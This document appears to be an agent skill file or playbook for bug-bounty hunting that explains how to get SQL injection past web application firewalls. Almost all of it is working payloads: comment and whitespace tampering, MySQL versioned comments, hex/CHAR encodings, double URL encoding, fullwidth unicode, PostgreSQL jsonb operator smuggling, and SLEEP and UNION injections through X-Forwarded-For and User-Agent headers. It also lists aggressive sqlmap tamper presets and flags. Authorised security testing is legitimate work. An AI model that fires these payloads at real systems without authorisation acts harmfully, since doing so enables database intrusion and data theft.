---
name: hunt-sqli-waf
description: WAF-evasion battery for SQLi 2025-2026 — inline/versioned comments, whitespace alternatives, operator swaps, hex/CHAR builder, double URL encode, fullwidth unicode, JSON-operator smuggle (PostgreSQL jsonb->>), header-vector injection (X-Forwarded-For/User-Agent), method/tamper rotation. Use when baseline ' UNION SELECT proves filtering (403/WAF block page) but backend is still injectable.
sources: portswigger_research, hackerone_public, modsecurity_rules, waf_bypass_community
report_count: 18
---

## Confirm It's WAF, Not Patch (2 min)

| Signal | Meaning |
|---|---|
| 403 + `ModSecurity`/`Cloudflare`/`AWS WAF` body on `UNION` but 200 on `UNIO` typo | WAF signature, backend untested |
| Same payload via `X-Forwarded-For` header triggers, via param doesn't | header logged into query (log-inject path) |
| `%55NION` (single-encode) blocked, `%2555NION` (double) passes | double-decode at backend |

## Tamper Ladder (try in order, stop at first differential)

1. **Whitespace:** `/**/` → `%09` `%0a` `%0c` `%0d` `%a0`
   `'/**/UNION/**/SELECT/**/1,2,3-- -`
2. **MySQL versioned comments:** `'/*!50000UNION*//*!50000SELECT*/1,2,3-- -`
3. **Case:** `'uNiOn sElEcT 1,2,3-- -`
4. **Operator swaps:** `=` → `LIKE`/`IN`/`BETWEEN`; `>` → `NOT BETWEEN 0 AND x`
5. **Hex/CHAR builder:** `0x61646d696e` / `CHAR(97,100,109,105,110)` (MSSQL) /
   `CHR(97)||CHR(100)` (PG/Oracle) — kills quote-signature.
6. **Double URL encode:** `%2555%256e%2569%256f%256e` (= UNION twice-encoded).
7. **Fullwidth unicode:** `ＵＮＩＯＮ` (U+FF35…) — normalizes at backend, not at WAF.
8. **JSON-operator smuggle (PG 2025):** `'||(SELECT '1')::jsonb->>'a'||'`
   — WAF tokenizer breaks on `->>`, backend parses JSON then SQL.
9. **Header vectors:** `X-Forwarded-For: 0'XOR(SLEEP(5))XOR'Z`,
   `User-Agent: '/**/UNION/**/SELECT/**/@@version-- -` — header lands in audit/log query.
10. **Method swap:** GET→POST, `X-HTTP-Method-Override`, `Content-Type: text/plain`
    (JSON-WAF only inspects `application/json`).

## sqlmap Tamper Presets

```
--tamper=space2comment,between,randomcase
--tamper=space2comment,versionedkeywords,randomcase,between
vendor: --tamper=modsecurityversioned,modsecurityzeroversioned (ModSecurity)
        --tamper=cloudflare (CF rule-set quirks)
```

## Verify Evasion = Real (not WAF-error echo)

- Evasion claim needs the *backend* differential: `1=1` vs `1=2` differ AFTER
  tamper applied, or UNION marker reflected. WAF-error text changing is NOT proof.
- sqlmap: `--batch --level=5 --risk=3 --threads=10` on the tampered vector only.

## Evidence Standard

SOLID = same blocked payload passes with tamper + backend differential
(TRUE/FALSE pair) captured. Report: blocked sample (403+rule id) vs passed
sample (status+len+marker), tamper used, rule id if leaked.
